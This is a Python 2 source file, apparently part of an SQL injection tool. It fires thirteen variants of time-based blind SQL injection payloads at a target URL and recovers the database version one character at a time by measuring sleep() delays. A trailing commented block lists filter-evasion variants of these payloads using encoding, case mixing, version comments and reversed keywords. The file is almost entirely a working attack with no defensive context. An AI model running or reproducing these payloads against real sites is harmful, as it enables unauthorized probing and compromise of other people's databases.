import os
import requests
import Common

delayTm = 3

def VersionInj(w):
	Common.LogsResult("-" * 80, w)
	Common.LogsResult("Version Injection", w)
	Common.LogsResult(Common.GetDateTime(), w)

	Common.Clear()
	Common.Logo()
	
	req = requests.get(w)
	OrgTm = int(req.elapsed.total_seconds())
	AvgTm = delayTm + OrgTm
	
	VerK = Common.NumberKeyboard
	VerK += Common.DotKeyboard


	WkId = 1
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	tPayload = "/**/and/**/(select/**/sleep(" + str(AvgTm) + "))"

	req = requests.get(w + tPayload)
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 2
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "--")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1" + "--"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 3
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "%23")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1" + "%23"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 4
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "/*")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1/*"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 5
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	tPayload = "'/**/and/**/(select/**/sleep(" + str(AvgTm) + "))"
	req = requests.get(w + tPayload)
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 6
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "--")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1--"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 7
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "%23")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1%23"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 8
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + tPayload + "/*")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1/*"
			req = requests.get(w + "'" + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 9
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	tPayload = "\"/**/and/**/(select/**/sleep(" + str(AvgTm) + "))"
	req = requests.get(w + tPayload)
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 10
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + '"' + tPayload + "--")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "\"/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1--"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return 


	WkId = 11
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + '"' + tPayload + "%23")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "\"/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1%23"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False

	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 12
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	req = requests.get(w + '"' + tPayload + "/*")
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "\"/**/and/**/(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1/*"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False
	
	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return


	WkId = 13
	bWk = True	
	cPos = 1
	kIdx = 0
	VerRes = ""

	tPayload = "+and+(select+sleep(" + str(AvgTm) + "))"

	req = requests.get(w + tPayload)
	PldTm = int(req.elapsed.total_seconds()) 

	if PldTm >= AvgTm:
		while bWk:
			aPayload = tPayload + "+and+(substring(version()," + str(cPos) + ",1)='"+VerK[kIdx]+"')=1"
			req = requests.get(w + aPayload)
			PldTm = int(req.elapsed.total_seconds()) 
			if PldTm >= AvgTm:
				VerRes += VerK[kIdx]
				print str(PldTm) + "|" + str(AvgTm) + "|" + VerRes
				cPos += 1
				kIdx = -1
			kIdx += 1
			if kIdx == len(VerK):
				if VerRes == "":
					print "False Postive"
				bWk = False
			elif VerRes == "000":
				print "False Postive"
				bWk = False



	if VerRes != "":
		VersionResult(WkId, VerRes, w)
		return

	VersionResultNotFound(WkId, w)


def VersionResult(WkId, vr, w):
	Common.LogsResult("["+ str(WkId) + "] Version Result : " + vr, w)
	Common.LogsResult(Common.GetTime(), w)	
	Common.LogsResult("-" * 80, w)
	print "["+ str(WkId) + "] Version Result : " + vr
	

def VersionResultNotFound(WkId, w):
	Common.LogsResult("Not found Version Result.", w)
	Common.LogsResult(Common.GetTime(), w)	
	Common.LogsResult("-" * 80, w)
	print "Not found Version Result."

def PayloadFinder():







'''
	print "%%41Nd/**/(%%53El%%45cT%20" + sleepTxt + ")/**/A%%4ed/**/(%%53uB%%53tRi%%4eg(%%56Er%%53iOn()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "%%41Nd/**/(%%53El%%45cT%20" + sleepTxt + ")/**/A%%4ed/**/(%%53uB%%53tRi%%4eg(%%56Er%%53iOn()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "+and+(select+" + sleepTxt + ")+and+(substring(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	
	print "/**//*50000and*//**/(/*50000select*/ " + sleepTxt + ")/**//*50000and*//**/(/*50000substring*/(/*50000version()*/," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/a/**/nd/**/(se/**/lect " + sleepTxt + ")/**/a/**/nd/**/(subs/**/tring(ve/**/rsion()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
	print "/**/REVERSE(dna)/**/(REVERSE(tceles) " + sleepTxt + ")/**/REVERSE(dna)/**/(REVERSE(gnirtsbus)(version()," + str(limit) + ",1)='"+VersionKeyboard[x]+"')=1"
'''